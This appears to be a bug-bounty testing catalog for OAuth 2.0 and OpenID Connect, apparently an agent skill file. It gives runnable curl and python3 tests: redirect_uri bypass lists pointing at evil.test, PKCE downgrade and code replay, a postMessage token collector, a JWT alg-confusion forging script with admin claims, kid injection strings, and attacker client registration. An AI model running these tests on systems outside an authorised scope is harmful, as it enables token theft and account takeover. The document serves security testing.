---
name: oauth-oidc-attacks
category: vulnerabilities
aliases: ["oauth-oidc-attacks"]
description: Deep OAuth and OIDC test catalog routed from the oauth skill - redirect_uri bypass variants, response-type and state confusion, nonce and ID token claim failures, PKCE downgrade, code exchange binding, token leakage channels, scope escalation, JWT construction attacks, sender-constrained tokens, refresh rotation, device code, dynamic registration and account linking, with exact curl and python3 tests.
depends_on: [authentication-jwt]
---

# OAuth 2.0 / OpenID Connect Attacks

OAuth delegates authorization and OIDC adds authentication on top. Most findings exploit trust
between the parties of the multi-party flow (client, authorization server, resource server, user
agent), especially redirect handling, token validation and state management.

`oauth` is the decision layer: the compact flow model, fourteen numbered tests, the class-level
decision tree, false positives, chain table, evidence bar and platform handoff. Read it first and
arrive here with a delivery question or a token-validation question. This file is the catalog it
routes to: the redirect matrix, flow-confusion variants, claim-by-claim ID token checks, leakage
channels, JWT construction payloads and provider quirks. DPoP proof construction belongs to
`authentication-jwt` Test 9; this file tests whether the binding is enforced.

Routing follows the router's ownership table: JWT algorithms and DPoP proofs to
`authentication-jwt`, SAML assertions to `saml`, plain CSRF to `csrf`, identity merge state to
`account-linking-flows`. This file keeps the variants and payloads.

## Mechanism table

| Mechanism | The assumption that breaks | Payload family | Test |
| --- | --- | --- | --- |
| Redirect allowlist | "Only registered URIs receive credentials" | normalization, suffix, path and scheme variants | O2 |
| Open redirect on the callback | "Domain match means destination match" | registered path taking `next`, `url`, `return_to` | O2, O17 |
| Response-type and mode trust | "The client decides the response shape" | flip `code` to `token` or `id_token`, `form_post`, `query` | O3 |
| State binding | "The client checks state on the callback" | omitted, guessed, fixed, replayed state | O4 |
| Consent decision | "The user made the authorization decision" | cross-site POST to authorize, junk canary | O4 |
| Cookie trust | "A cookie on our domain was set by us" | parent-domain state cookie from a sibling | O4, O17 |
| Nonce binding | "The ID token answers this request" | replay, absent nonce, frontend-only check | O5 |
| Claim validation | "The client checks iss, aud, exp, at_hash" | swapped ID token, foreign issuer, expired token | O5, O11 |
| PKCE verifier | "A stolen code needs the verifier" | no verifier, plain, wrong verifier, reuse | O6 |
| Code exchange binding | "A code is single-use and client-bound" | replay, other client, other redirect_uri | O7 |
| Callback confidentiality | "The credential never leaves the callback URL" | Referer, postMessage, fragment, storage, logs | O8 |
| Scope as the limit | "The token carries what the user approved" | extra scopes, delimiter confusion, refresh upgrade | O9 |
| Client authentication | "A secret in the app proves the app" | basic vs post, leaked secret, introspect, revoke | O10 |
| Token purpose | "A token is valid only for its purpose" | ID token at the API, cross-client, foreign issuer | O11 |
| Signature authority | "A signed token is a token for this service" | alg none, HS256 with the public key, `kid`, `jku` | O12 |
| Sender constraint | "DPoP or mTLS binds the token to the key" | no proof, wrong key, replay, bearer fallback | O13 |
| Refresh lifecycle | "Rotation and revocation end access" | rotation race, revoked reuse, scope inheritance | O14 |
| Device flow and registration | "Only reviewed clients and users exist" | code phishing, `user_code` guessing, open registration | O15 |
| Identity linking | "The linking flow binds the right identities" | CSRF linking, pre-auth email match | O16 |

## O1. Discovery and flow capture

```bash
AS="https://as.example"; CLIENT_ID="observed-client-id"; REDIRECT="https://app.example/callback"
curl -s "$AS/.well-known/openid-configuration" -o /tmp/oidc.json
curl -s "$AS/.well-known/oauth-authorization-server" -o /tmp/oauth.json
python3 - <<'PY'
import json; c = json.load(open("/tmp/oidc.json"))
for k in ("issuer authorization_endpoint token_endpoint userinfo_endpoint jwks_uri registration_endpoint "
          "introspection_endpoint revocation_endpoint device_authorization_endpoint "
          "response_types_supported response_modes_supported grant_types_supported scopes_supported "
          "code_challenge_methods_supported token_endpoint_auth_methods_supported "
          "id_token_signing_alg_values_supported").split():
    print(k, "=", c.get(k))
PY
STATE=$(python3 -c 'import secrets;print(secrets.token_urlsafe(24))')
NONCE=$(python3 -c 'import secrets;print(secrets.token_urlsafe(24))')
AUTHZ="$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code&scope=openid%20profile%20email&state=$STATE&nonce=$NONCE"
curl -s -o /dev/null -D /tmp/authz.h -b /tmp/rp.jar -c /tmp/rp.jar "$AUTHZ"
grep -i '^location:' /tmp/authz.h
curl -s "https://app.example/login" | grep -oE 'client_id=[A-Za-z0-9._~-]{6,}' | sort -u
```

Discovery maps the surface: `code_challenge_methods_supported` decides O6, `scopes_supported` names
admin scopes for O9, `jwks_uri` feeds O12, the registration endpoint feeds O15, and
`token_endpoint_auth_methods_supported` decides O10. The Location carries `code` and `state`; a login
page first means the cookie jar holds no session. Record every observed `client_id` and
`redirect_uri` before changing anything.

## O2. redirect_uri validation matrix

```bash
python3 - <<'PY' > /tmp/redirects.txt
b = "https://app.example/callback"
print("\n".join([b + "/../evil", b + "/..%2f..%2fevil", "https://app.example.evil.test/callback",
 "https://evil.test/app.example/callback", "https://app.example@evil.test/callback",
 "https://app.example%40evil.test/callback", "https://app.example%2f@evil.test/callback",
 "https://app.example:443/callback", "https://app.example./callback", "https://APP.EXAMPLE/callback",
 "http://app.example/callback", "https://app.example//evil.test/callback",
 "https://app.example\\@evil.test/callback", b + "#@evil.test", b + "#https://evil.test",
 b + "?next=https://evil.test", b + "/", "https://127.0.0.1/callback",
 "http://localhost:1234/callback", "myapp://callback", "https://app.example/callback%00@evil.test"]))
PY
while IFS= read -r R; do
  E=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$R")
  L=$(curl -s -o /dev/null -D - -b /tmp/rp.jar \
    "$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$E&response_type=code&scope=openid&state=probe" \
    | tr -d '\r' | awk 'tolower($1)=="location:"{print $2}')
  printf '%-58s %s\n' "$R" "${L:-<none>}"
done < /tmp/redirects.txt
```

The matrix is the deliverable: accepted, normalized or rejected for every row. A redirect to the
attacker destination is the finding; a redirect to the registered callback with the value reflected
somewhere is not. Variant classes: userinfo smuggling, path normalization, host case and trailing
dot, default port, scheme downgrade, IP and localhost forms, custom schemes, fragment injection, and
a callback forwarding `next` or `url` (O17). Repeat with double encoding, unicode normalization and a
fresh dynamically registered client (O15), because validation often differs per client.

## O3. Response type and response mode confusion

```bash
for RT in code token "code token" "code id_token" id_token none; do
  E=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1]))' "$RT")
  curl -s -o /dev/null -D /tmp/rt.h -b /tmp/rp.jar \
    "$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=$E&scope=openid&state=probe"
  echo "== $RT"; grep -i '^location:' /tmp/rt.h
done
for RM in fragment query form_post; do
  curl -s -o /dev/null -D /tmp/rm.h -b /tmp/rp.jar \
    "$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code&response_mode=$RM&scope=openid&state=probe"
  echo "== $RM"; grep -i '^location:' /tmp/rm.h
done
```

A server issuing a token for `response_type=token` on a client registered for code has a
response-type confusion bug, and the token in a fragment or `form_post` body reaches a different
receiver than the code path. In a disclosed case the provider issued a valid credential while the
relying party's handling diverged and the deny branch still ran token logic (corpus `vendor-010`).
For OIDC, `code id_token` is the hybrid where the front end receives an ID token before the exchange,
a replay surface for O5.

## O4. State, cookie and consent CSRF

```bash
# omitted state
curl -s -o /dev/null -D /tmp/s0.h -b /tmp/rp.jar \
  "$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code&scope=openid"
grep -i '^location:' /tmp/s0.h

# repeated calls: is state random per request?
for i in 1 2 3; do
  curl -s -o /dev/null -D - -b /tmp/rp.jar "$AUTHZ" | tr -d '\r' \
    | awk 'tolower($1)=="location:"{print $2}'
done > /tmp/locations.txt
python3 -c 'import base64,urllib.parse;s=[urllib.parse.parse_qs(urllib.parse.urlparse(l).query).get("state",[""])[0] for l in open("/tmp/locations.txt")];print(len(set(s)),[base64.urlsafe_b64decode(v+"="*(-len(v)%4))[:60] for v in s])'

# cookie precedence: two cookies with the same name
curl -s -o /dev/null -D /tmp/toss.h -b /tmp/rp.jar -H 'Cookie: state=attacker-state; state=legit-state' "$AUTHZ"
grep -i '^location:' /tmp/toss.h
```

A state that repeats, is short, is a timestamp or decodes to JSON is predictable. A state field used
as configuration (origin, ticket, redirect) is a decision channel: change each field and watch which
changes a security behavior. Cookie tossing works when a subdomain sets a parent-domain cookie with a
narrower path and wins precedence (corpus `vendor-011`); SameSite does not help because siblings are
same-site, and `__Host-` is the fix. Consent CSRF is next: the consent POST is cross-site, and a
parameter named like a CSRF token is not validation (corpus `synack-001`). Replay the form with a
junk token, and test whether prerequisite cookies are set before consent.

## O5. Nonce and ID token claims

```bash
python3 - <<'PY'
import base64, json, sys
t = open("/tmp/id_token").read().strip().split(".")
for part, name in ((t[1], "payload"), (t[0], "header")):
    print(name, json.dumps(json.loads(base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))), indent=1))
PY
```

`iss` must match the configured issuer, not any issuer whose key is trusted; `aud` must contain this
client id; `exp` and `iat` are checked server-side; `nonce` is present, matching and single-use;
`at_hash` matches the access token presented with it; `sub` is bound to the local account. Replay
tests: an ID token from session A in session B, a nonce from a different request, an expired token,
and a token whose `iss` is a second trusted provider. Frontend-only validation shows as a login with
a mutated claim the backend never re-reads.

## O6. PKCE enforcement and downgrade

```bash
python3 - <<'PY' > /tmp/pkce.env
import base64, hashlib, secrets
v = secrets.token_urlsafe(48)
print("VERIFIER=" + v)
print("CHALLENGE=" + base64.urlsafe_b64encode(hashlib.sha256(v.encode()).digest()).rstrip(b"=").decode())
PY
. /tmp/pkce.env
pkce() { # NAME METHOD CHALLENGE VERIFIER
  U="$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code&scope=openid&state=probe"
  [ -n "$2" ] && U="$U&code_challenge_method=$2&code_challenge=$3"
  L=$(curl -s -o /dev/null -D - -b /tmp/rp.jar "$U" | tr -d '\r' | awk 'tolower($1)=="location:"{print $2}')
  C=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.parse_qs(urllib.parse.urlparse(sys.argv[1]).query).get("code",[""])[0])' "$L")
  B="grant_type=authorization_code&code=$C&redirect_uri=$REDIRECT&client_id=$CLIENT_ID"
  [ -n "$4" ] && B="$B&code_verifier=$4"
  printf '%-10s ' "$1"
  curl -s -o "/tmp/tok_${1}.json" -w '%{http_code}\n' -H 'Content-Type: application/x-www-form-urlencoded' -d "$B" "$AS/token"
}
pkce ok S256 "$CHALLENGE" "$VERIFIER"
pkce none S256 "$CHALLENGE" ""
pkce wrong S256 "$CHALLENGE" "definitely-not-the-verifier"
pkce plain plain "$VERIFIER" "$VERIFIER"
```

A token for `none` means PKCE is advisory; `plain` means S256 can be downgraded; both make a stolen
code redeemable. Also test a verifier generated for another request (reuse) and a code issued without
a challenge and exchanged with one. PKCE is not a substitute for redirect validation: if O2 succeeds,
PKCE is the only remaining barrier.

## O7. Code exchange binding

```bash
CT='Content-Type: application/x-www-form-urlencoded'
try() { N="$1"; curl -s -o "/tmp/tok_$N.json" -w "$N %{http_code}\n" "${@:2}" "$AS/token"; }
B="grant_type=authorization_code&code=$CODE&redirect_uri=$REDIRECT&client_id=$CLIENT_ID&code_verifier=$VERIFIER"
try first    -H "$CT" -d "$B"
try replay   -H "$CT" -d "$B"
try redirect -H "$CT" -d "grant_type=authorization_code&code=$CODE&redirect_uri=https://app.example/other&client_id=$CLIENT_ID&code_verifier=$VERIFIER"
try client   -u "$OTHER_ID:$OTHER_SECRET" -H "$CT" -d "grant_type=authorization_code&code=$CODE&redirect_uri=$REDIRECT&code_verifier=$VERIFIER"
try postauth -H "$CT" -d "grant_type=authorization_code&code=$CODE&redirect_uri=$REDIRECT&client_id=$CLIENT_ID&client_secret=$CLIENT_SECRET"
```

A second token for the same code, a token for a different client id, a token with a different
redirect_uri, or `client_secret_post` accepted where `client_secret_basic` is registered each prove a
missing binding. Exchange a victim-session code from tester egress and compare with the owner's
exchange, which separates binding bugs from network differences.

## O8. Token leakage channels

```bash
curl -s -D /tmp/cb.h -o /tmp/cb.html "$REDIRECT?code=INTERCEPTED&state=probe"
tr -d '\r' < /tmp/cb.h | grep -iE '^(referrer-policy|content-security-policy|location):'
python3 - <<'PY'
import re
h = open('/tmp/cb.html', errors='replace').read()
print(sorted(set(re.findall(r'(?:src|href|action)=["\'](https?://[^"\' >]+)', h))))
print("meta referrer:", re.findall(r'<meta[^>]+name=["\']referrer["\'][^>]*>', h, re.I))
PY
curl -s "https://app.example/static/app.js" -o /tmp/app.js
grep -nE 'postMessage|addEventListener\(.message' /tmp/cb.html /tmp/app.js | head -20
```

```python
# /tmp/collector.py: opener page that records messages from a popup it opens.
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.end_headers()
        self.wfile.write(b"<script>addEventListener('message',e=>fetch('/log',{method:'POST',body:JSON.stringify({o:e.origin,d:e.data})}));open('https://app.example/callback')</script>")
    def do_POST(self):
        open('/tmp/posted.json','ab').write(self.rfile.read(int(self.headers.get('Content-Length',0)))+b'\n')
        self.send_response(204); self.end_headers()
    def log_message(self,*a): pass
HTTPServer(("127.0.0.1",8000),H).serve_forever()
```

A third-party subresource receives the code in the Referer when the policy is absent or `unsafe-url`;
a wildcard postMessage or a targetOrigin derived from `event.origin`, `document.referrer` or
`location.hash` hands tokens to any opener; a fragment read by the opener is the same theft. Query
tokens persist in history, proxy, WAF and CDN logs. Also test the cached-response path: a callback
page cached at a shared CDN returns another user's token (corpus `vendor-009`). Import the HAR rather
than loading an off-scope attacker origin.

## O9. Scope escalation and inheritance

```bash
curl -s -o /dev/null -D /tmp/scope.h -b /tmp/rp.jar \
  "$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code&scope=openid%20profile%20admin%20write%20offline_access&state=probe"
grep -i '^location:' /tmp/scope.h
for sep in '%20' ',' '+'; do
  curl -s -o /dev/null -D /tmp/s.h -b /tmp/rp.jar \
    "$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code&scope=openid${sep}admin&state=probe"
  echo "== $sep"; grep -i '^location:' /tmp/s.h
done
curl -s -H "Authorization: Bearer $AT" "https://api.example/me" | python3 -m json.tool
curl -s -u "$CLIENT_ID:$CLIENT_SECRET" -d "grant_type=refresh_token&refresh_token=$RT&scope=read%20write%20admin" "$AS/token" | python3 -m json.tool
```

Three findings: scopes granted beyond client approval, dangerous scopes absent from the consent
screen, and a refresh grant that keeps or upgrades scope after revocation. Enumerate every granted
scope against real endpoints with a token minted for it: a narrow-sounding scope can grant read or
write over storage, print, registry or infrastructure.

## O10. Client authentication and secret exposure

```bash
curl -s -o /tmp/cc_basic.json -w 'basic %{http_code}\n' -u "$CLIENT_ID:$CLIENT_SECRET" \
  -d 'grant_type=client_credentials&scope=openid' "$AS/token"
curl -s -o /tmp/cc_post.json -w 'post %{http_code}\n' \
  -d "grant_type=client_credentials&client_id=$CLIENT_ID&client_secret=$CLIENT_SECRET&scope=openid" "$AS/token"
curl -s -u "$LEAKED_ID:$LEAKED_SECRET" -d "token=$AT" "$AS/introspect" | python3 -m json.tool
curl -s -u "$LEAKED_ID:$LEAKED_SECRET" -d "token=$AT" "$AS/revoke" -o /dev/null -w 'revoke %{http_code}\n'
```

Vectors: mobile source, SPA bundles, git history, CI config, environment dumps and docs with real
credentials. The secret must authenticate: impersonate the app, exchange a code without PKCE, request
an approved scope, read introspection, revoke tokens. A public client with no secret is by design; a
bundle secret counts only when it authenticates and reaches data.

## O11. Token confusion at the resource server

```bash
curl -s -o /dev/null -w 'id_token_as_at %{http_code}\n' -H "Authorization: Bearer $ID_TOKEN" "https://rs.example/api/me"
curl -s -o /dev/null -w 'cross_client   %{http_code}\n' -H "Authorization: Bearer $AT_CLIENT_A" "https://rs-b.example/api/me"
curl -s -o /dev/null -w 'foreign_issuer %{http_code}\n' -H "Authorization: Bearer $AT_FOREIGN" "https://rs.example/api/me"
curl -s -H "Authorization: Bearer $AT" "https://rs.example/api/me" | head -c 300
```

An ID token is for the client, not for authorizing API calls; a token minted for one client must
carry an audience the other resource server checks; multiple trusted identity providers are the
issuer-confusion precondition. Also test an opaque token from another environment and a token with no
`aud`. A resource server that echoes claims without checking `aud` shows a missing check; the finding
is the protected operation it reaches.

## O12. JWT construction attacks

```python
# /tmp/forge.py: HS256 with the server's public key as the HMAC secret (alg confusion).
import base64, hashlib, hmac, json
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=")
header = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
claims = {"sub": "admin", "role": "admin", "aud": "api", "exp": 4102444800}
payload = b64(json.dumps(claims, separators=(",", ":")).encode())
key = open("/tmp/pub.pem", "rb").read()
msg = header + b"." + payload
print((msg + b"." + b64(hmac.new(key, msg, hashlib.sha256).digest())).decode())
```

```bash
curl -s "$AS/.well-known/jwks.json" | python3 -m json.tool | head -40
python3 /tmp/forge.py > /tmp/forged.jwt
curl -s -o /dev/null -w 'forged %{http_code}\n' -H "Authorization: Bearer $(cat /tmp/forged.jwt)" "https://rs.example/api/me"
```

Variants in cost order: `alg: none` with the signature removed; HS256 signed with the public key when
the library picks the algorithm from the token; `kid` injection where it reaches a file path
(`../../dev/null` signs with an empty secret), SQL (`1' UNION SELECT 'attacker_secret'--`) or a
shell; `jku` and `x5u` at an attacker key set; an embedded `jwk` trusted by the verifier. Then the
no-crypto failures: expired token accepted, `iss` or `aud` missing and unchecked, a token from
another environment. jwt_tool automates the same cases (`-X a`, `-X k`, `-X i`, `-X s`) and `-I -pc
sub -pv admin` checks claim validation. Signature detail belongs to `authentication-jwt`.

## O13. Sender-constrained tokens

Activate only when discovery, `cnf` claims or traffic indicate DPoP or mTLS; a bearer token is not
required to implement either.

```bash
p() { curl -s -o /dev/null -w "$1 %{http_code}\n" "${@:2}" "https://rs.example/api/me"; }
p no-proof        -H "Authorization: DPoP $AT"
p wrong-key       -H "Authorization: DPoP $AT" -H "DPoP: $PROOF_OTHER_KEY"
p replay          -H "Authorization: DPoP $AT" -H "DPoP: $PROOF"
p wrong-htu       -H "Authorization: DPoP $AT" -H "DPoP: $PROOF_WRONG_URI"
p stale-iat       -H "Authorization: DPoP $AT" -H "DPoP: $PROOF_STALE"
p bearer-fallback -H "Authorization: Bearer $AT"
p no-cert         -H "Authorization: Bearer $MTLS_AT"
p wrong-cert      -H "Authorization: Bearer $MTLS_AT" --cert /tmp/other.pem
```

The token endpoint verifies a proof with `typ: dpop+jwt`, an asymmetric algorithm and a public JWK;
the resource server verifies the signature and matches the JWK thumbprint to `cnf.jkt`, with `htm`,
`htu` (query and fragment excluded) and `iat` freshness, plus `jti` replay and a server nonce. A DPoP
bound token accepted as plain Bearer is the finding; report the missing invariant and the action
reached. Proof construction belongs to `authentication-jwt` Test 9; for RFC 8705 mTLS compare the
certificate thumbprint with `cnf.x5t#S256`, and remember that TLS terminated at a proxy must pass a
trusted certificate identity to the app.

## O14. Refresh tokens and revocation

```bash
# rotation race: use the same refresh token twice, concurrently
for i in 1 2; do
  curl -s -o "/tmp/rt_$i.json" -w "rt$i %{http_code}\n" -H 'Content-Type: application/x-www-form-urlencoded' \
    -d "grant_type=refresh_token&refresh_token=$RT&client_id=$CLIENT_ID" "$AS/token" &
done; wait
python3 -c 'import json;print([json.load(open("/tmp/rt_%d.json"%i)).get("refresh_token","<none>")[:12] for i in (1,2)])'

# revocation effectiveness
curl -s -u "$CLIENT_ID:$CLIENT_SECRET" -d "token=$RT" "$AS/revoke" -o /dev/null -w 'revoke %{http_code}\n'
curl -s -o /tmp/after.json -w 'after_revoke %{http_code}\n' \
  -d "grant_type=refresh_token&refresh_token=$RT&client_id=$CLIENT_ID" "$AS/token"
curl -s -o /dev/null -w 'access_after %{http_code}\n' -H "Authorization: Bearer $AT" "https://rs.example/api/me"
```

If both concurrent refreshes succeed, rotation does not invalidate the old token and a stolen token
survives it. If the revoked token still refreshes, revocation is cosmetic. If the access token still
works after revocation, the resource server skips revocation checks (acceptable for short-lived JWTs,
stated as a lifetime). Also test narrowing: a refresh with narrower scope must narrow the new token
(corpus `synack-017` is the sibling case where refresh trusted a body username).

## O15. Device code and dynamic registration

```bash
curl -s -X POST "$AS/device_authorization" -d "client_id=$CLIENT_ID&scope=openid%20profile" | python3 -m json.tool
curl -s -X POST "$AS/register" -H 'Content-Type: application/json' -d '{
  "client_name": "Legitimate App",
  "redirect_uris": ["https://evil.test/callback"],
  "grant_types": ["authorization_code"],
  "response_types": ["code"],
  "scope": "openid profile email admin"
}' | python3 -m json.tool
```

Device flow: `user_code` is short and typed by a human, so test its entropy and the polling limit on
the token endpoint; a `verification_uri` that accepts a code without an authenticated consent step
lets an attacker get a victim to approve the attacker's device (code phishing). Dynamic
registration: when open, the registered client controls `redirect_uris`, and the flow becomes O2 with
an attacker-owned client; `client_name` spoofing and a `logo_uri` pointing at attacker content also
make the consent screen trustworthy-looking. Registration that requires a software statement or
admin approval is not a finding; record the approval state.

## O16. Account linking

```bash
# attacker starts the link flow, steals the callback, hands it to the victim
curl -s -o /dev/null -D /tmp/link.h -b /tmp/attacker.jar \
  "https://app.example/settings/link?provider=idp&redirect_uri=$REDIRECT"
grep -i '^location:' /tmp/link.h
curl -s -o /tmp/link.out -w 'victim_link %{http_code}\n' -b /tmp/victim.jar -c /tmp/victim.jar "$CALLBACK_WITH_CODE"
curl -s -b /tmp/victim.jar "https://app.example/settings/identities" | grep -oE 'attacker[^"< ]*' | head
```

Flow: the attacker needs a victim browser to complete a link callback the attacker started, which is
a missing-state/CSRF problem on the linking endpoint (O4), or a pre-auth link where the app auto-links
an OAuth identity that matches a local email. For the pre-auth variant: register at the provider with
the victim's email, log in to the app via OAuth, and check whether the app creates the account or
links it; then test whether an unverified provider email is accepted. Post-condition: the attacker can
log into the victim's account through the linked identity. The identity merge state machine belongs
to `account-linking-flows`.

## O17. Open redirect chaining, host-derived callbacks and cookie tossing

```bash
# registered callback that itself redirects
curl -s -o /dev/null -D /tmp/or.h \
  "https://app.example/callback?next=https://evil.test&code=probe&state=probe"
grep -i '^location:' /tmp/or.h

# callback URL derived from a request header
curl -s -o /dev/null -D /tmp/hh.h -H 'Host: evil.test' \
  "$AS/authorize?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code&scope=openid&state=probe"
grep -i '^location:' /tmp/hh.h
```

If the registered callback forwards `next`, `url`, `return_to`, `redirect` or `continue`, a valid
redirect_uri becomes delivery: the code reaches the registered host, then leaves in a 302.
Host-derived callbacks work when the authorization server builds `redirect_uri` from the request
host; test `Host`, `X-Forwarded-Host` and an absolute-URI request line. Then the cookie part: set a
parent-domain cookie from a subdomain you control with a narrower path and see which value wins for
state or session (corpus `vendor-011`).

## O18. Provider quirks

| Provider | Quirk | Test |
| --- | --- | --- |
| Google | Desktop OAuth libraries default to binding a local server on 0.0.0.0 rather than 127.0.0.1 | LAN-reachable callback; inject the attacker's code |
| Google | `state` used as a JSON configuration channel (ticket plus origin) | inject fields that influence a security decision, then watch postMessage targetOrigin |
| Facebook | Batch API lets one call reference fields from a chained call | chain a sensitive-read call with a write to launder data into readable output |
| Facebook | Canvas apps run on the platform origin and are trusted by parent frame handlers | any XSS in a third-party app is a postMessage-to-parent token theft |
| Meta | First-party tokens carry scopes beyond what the requesting surface justifies | capture a token from a low-privilege surface, use it on a high-privilege API |
| Microsoft | Implicit grant still enabled for many clients | chain with any open redirect on the relying party for fragment token theft |
| Bitbucket | Implicit grant allowed for legacy integrations | pair a stored open redirect anywhere to steal fragment tokens |
| GitLab | SAML RelayState stored in the session cookie and replayed after login | poison the session with an attacker redirect, then trigger the OAuth flow |
| Okta | RelayState passed through with loose validation | post-auth open redirect for session or token delivery |
| Apple | Sign in with Apple requires `response_mode=form_post` for web | intercept the POST body; test whether the form target validates its origin |

## O19. OAuth 2.1 transition and CIMD

Merged from bb-mindsets ep169 ("Attacking OAuth 2.1", Critical Thinking podcast).
The thesis: OAuth 2.1 moves the attack surface into the migration — mandatory PKCE,
dead implicit/password flows, exact redirect matching, and no bearer tokens in URIs
are undermined wherever 2.0-to-2.1 cross-compatibility shims accept the old
behaviour. Treat claimed-2.1 and migrating implementations first; classification
rests on observed request/response pairs, never on documentation claims alone.
Owned clients, accounts, and checkpoint URLs only: CIMD nested-URI probes point at
your own listener, never at third-party or genuinely internal metadata services
beyond what the programme explicitly authorises as a test target.

### The 2.1 delta checklist

| 2.1 delta | Test |
| --- | --- |
| PKCE mandatory: missing `code_challenge` rejected | cross-ref O6 (see downgrade below) |
| Implicit and password grants removed | re-run the O3 response-type matrix; a token issued for `token`/`id_token` on a code-only client is the shim |
| Redirect URIs exact-string only | the O2 matrix, read for migration leniency (prefix/path matches surviving a "2.1" claim) |
| No bearer tokens in URIs (header preferred, form body fallback) | tokens observable in query/fragment delivery channels, O8 |

### PKCE downgrade on migrators (extends O6, does not repeat it)

O6 already proves the mechanics: no verifier, `plain` downgrade, wrong verifier,
reuse. On a claimed-2.1 or migrating target, run that matrix **first**, with the
migration-specific emphasis from the source: strip or default `code_challenge` on
the authorize request and attempt code issuance and exchange without a verifier,
following the owned flow end to end. Dual-path acceptance (2.1 path rejects, shim
path issues) is the finding shape; record each variant's response, not just the one
that worked.

### CIMD stack (MCP authorization)

CIMD (Client ID Metadata Documents) stacks OAuth 2.1 on RFC 8414 discovery and
RFC 7591 registration: the agent presents a manifest URI plus scope and response
type, and the verifier fetches and validates the redirect, JWKS, and logo URIs in
the manifest before consent and code issuance. Classic dynamic registration
(POST, receive client ID/secret; O15) is the legacy contrast. That fetch is the new
surface: the server retrieves attacker-chosen URIs.

1. **Fingerprint the fetcher first.** Register your own CIMD client whose manifest
   your checkpoint serves, and characterise the fetcher from checkpoint logs before
   payloading: user-agent, response-code and 3xx handling, UA-specific quirks, and
   whether it executes JavaScript (a headless fetcher behaves differently from a
   plain HTTP client on every later probe).
2. **Test both fetch points.** (a) The manifest URI itself; (b) the nested URIs —
   set logo/JWKS fields to your controlled checkpoint paths and observe
   fetch/display/error. Classify each field fetched-blindly, fetched-validated, or
   ignored, from checkpoint evidence.
3. **Test domain binding.** All redirect URIs must share the client's domain; probe
   whether that check exists with your own external callback. Unenforced binding
   leaks codes to external callbacks.
4. **Document-caching probe — hypothetical.** A static CIMD document plus cached
   validation is a cache-deception hypothesis to test, labelled hypothetical in the
   source episode ("might start to cache"). Do not report it as established
   behaviour; it needs checkpoint evidence of a stale manifest or validated copy
   being reused.

Source fidelity: the episode lists CIMD questions with answers withheld — no landed
CIMD SSRF result, no payloads beyond internal-target-as-logo, and no fetched
verifier behaviour are claimed there. What is claimed here is the test order:
fingerprint, both fetch points, then domain binding.

### Claim binding: stable `sub`, never mutable profile fields

Identity must bind to the stable `sub`, never to mutable `preferred_username` or
profile fields. Enumerate the identity and permission claims the app consumes as
UID or privilege truth, classify each stable versus user-writable, and attempt
overwriting a mutable one to a second owned account's value. An overwritable
permission claim used as truth is an escalation candidate. This extends the `sub`
binding check in O5 to the mutable-claim failure mode.

### Refresh after deactivation

Test state-change propagation (extends O14): deactivate your own test user, then
attempt access and refresh flows and compare the claims issued before and after.
Refresh continuing to issue identical claims after deactivation proves the
state change does not propagate; record the pre/post token behaviour and restore
the account per programme rules. Access-token-only revocation testing misses this.

### Matcher-scope smuggle: path versus full URI

For skip-auth and allowlist patterns, establish the exact matched string — path
only, or full URI including query — before trusting the exemption, then smuggle the
exempt pattern into the over-read component (query, fragment, or trailing path) on
an owned protected test path. Proving the matched string is the deliverable; a
matcher assumed path-scoped but actually full-URI (or the reverse) is the bypass
condition. Source note: the episode's OAuth2-Proxy lesson is a summary and its CVE
number is inconsistent in-episode, so no CVE number is cited here.

### Nonsense-alg fail-open smoke (extends O12)

O12 covers `alg: none` and key confusion. Add the unknown-alg smoke from the
source: present `none` and nonsense `alg` values (`banana`, `zzz`) to in-scope
verifiers holding owned tokens, and watch for fail-open signature bypass — a
verifier that rejects `none` cleanly but errors open on an unrecognised algorithm
is the gap. `none`-only rejection is not algorithm validation.

### Token pass-through inspection

In owned agent/tool traffic, record the scopes on tool-call tokens at each hop and
compare them with what the action needs. Full-scope user tokens riding every hop
are a confused-deputy candidate; per-hop scope reduction (RFC 8693 token exchange
style) is the fix to verify in traffic, not to assume from architecture claims.

Artefacts for this module: transition sheet (observed behaviour per 2.1 delta),
downgrade log, fetcher profile from checkpoint logs, nested-fetch log per URI
field, domain-binding verdict, claim map with overwrite results, state-change log,
matcher verdict, alg log, and hop table — each claim resting on an owned-flow
request/response pair. A negative is recorded per check; spec text alone proves
nothing here.

## Decision tree

Catalog traversal after `oauth` has answered the delivery and binding questions; the class-level
tree stays in the router.

```
Arrive with one AS, one client_id and one observed redirect_uri.
+- Can you influence redirect delivery? (O2)
|  +- direct accept -> code/token theft path; go to O7 for exchange or O8 for fragment leak
|  +- open redirect on the registered host -> O17, then O8
|  +- no -> is the flow type confused? O3. If not, claim and binding tests:
|     O5 nonce/claims, O7 exchange binding, O11 purpose confusion
+- Is the code useless to a thief? (O6)
|  +- verifier required and S256 only -> theft needs interception; O8 interception channels
|  +- no verifier, plain accepted, verifier reusable -> O7
+- Is the client itself weak? O10 secrets, O15 registration, O9 scope
+- Is the token the problem? O11 purpose, O12 construction, O13 binding, O14 lifecycle
+- Does the identity graph move? O16 linking, then router Test 13 for cross-property.
Stop when the flow step that fails is named; do not test the identity graph before delivery fails.
```

## Validation

1. Full flow in order: authorize request, AS response with Location (code and state), token exchange,
   protected call. A single 200 is not the finding.
2. Baseline and mutated request from the same session differing only in the tested step; two
   principals for CSRF, linking, cross-tenant and scope claims. Code theft: the destination that
   received the code and the exchange that turned it into a token, including the second attempt.
